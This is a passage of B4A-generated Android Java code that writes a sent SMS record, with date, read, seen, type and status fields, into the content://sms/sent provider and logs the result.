_cv.RunMethod("put",new Object[]{(Object)("date_sent"),(Object)(_now)});
 //BA.debugLineNum = 787;BA.debugLine="cv.RunMethod(\"put\", Array(\"read\", 1))";
_cv.RunMethod("put",new Object[]{(Object)("read"),(Object)(1)});
 //BA.debugLineNum = 788;BA.debugLine="cv.RunMethod(\"put\", Array(\"seen\", 1))";
_cv.RunMethod("put",new Object[]{(Object)("seen"),(Object)(1)});
 //BA.debugLineNum = 789;BA.debugLine="cv.RunMethod(\"put\", Array(\"type\", 2))";
_cv.RunMethod("put",new Object[]{(Object)("type"),(Object)(2)});
 //BA.debugLineNum = 790;BA.debugLine="cv.RunMethod(\"put\", Array(\"status\", -1))";
_cv.RunMethod("put",new Object[]{(Object)("status"),(Object)(-1)});
 //BA.debugLineNum = 791;BA.debugLine="Dim ctxt As JavaObject";
_ctxt = new anywheresoftware.b4j.object.JavaObject();
 //BA.debugLineNum = 792;BA.debugLine="ctxt.InitializeContext";
_ctxt.InitializeContext(processBA);
 //BA.debugLineNum = 793;BA.debugLine="Dim cr As JavaObject = ctxt.RunMethod(\"getConten";
_cr = new anywheresoftware.b4j.object.JavaObject();
_cr = (anywheresoftware.b4j.object.JavaObject) anywheresoftware.b4a.AbsObjectWrapper.ConvertToWrapper(new anywheresoftware.b4j.object.JavaObject(), (java.lang.Object)(_ctxt.RunMethod("getContentResolver",(Object[])(anywheresoftware.b4a.keywords.Common.Null))));
 //BA.debugLineNum = 794;BA.debugLine="Dim uri As JavaObject";
_uri = new anywheresoftware.b4j.object.JavaObject();
 //BA.debugLineNum = 795;BA.debugLine="uri.InitializeStatic(\"android.net.Uri\")";
_uri.InitializeStatic("android.net.Uri");
 //BA.debugLineNum = 796;BA.debugLine="Dim sentUri As Object = uri.RunMethod(\"parse\", A";
_senturi = _uri.RunMethod("parse",new Object[]{(Object)("content://sms/sent")});
 //BA.debugLineNum = 797;BA.debugLine="Dim out As Object = cr.RunMethod(\"insert\", Array";
_out = _cr.RunMethod("insert",new Object[]{_senturi,(Object)(_cv.getObject())});
 //BA.debugLineNum = 798;BA.debugLine="Log(\"WriteSmsToSentBox out=\" & out)";
anywheresoftware.b4a.keywords.Common.LogImpl("41179668","WriteSmsToSentBox out="+BA.ObjectToString(_out),0);
 } 
       catch (Exception e22) {
			processBA.setLastException(e22); //BA.debugLineNum = 800;BA.debugLine="Log(\"WriteSmsToSentBox: \" & LastException)";
anywheresoftware.b4a.keywords.Common.LogImpl("41179670","WriteSmsToSentBox: "+BA.ObjectToString(anywheresoftware.b4a.keywords.Common.LastException(processBA)),0);
 };
 //BA.debugLineNum = 802;BA.debugLine="End Sub";
return "";
}
}
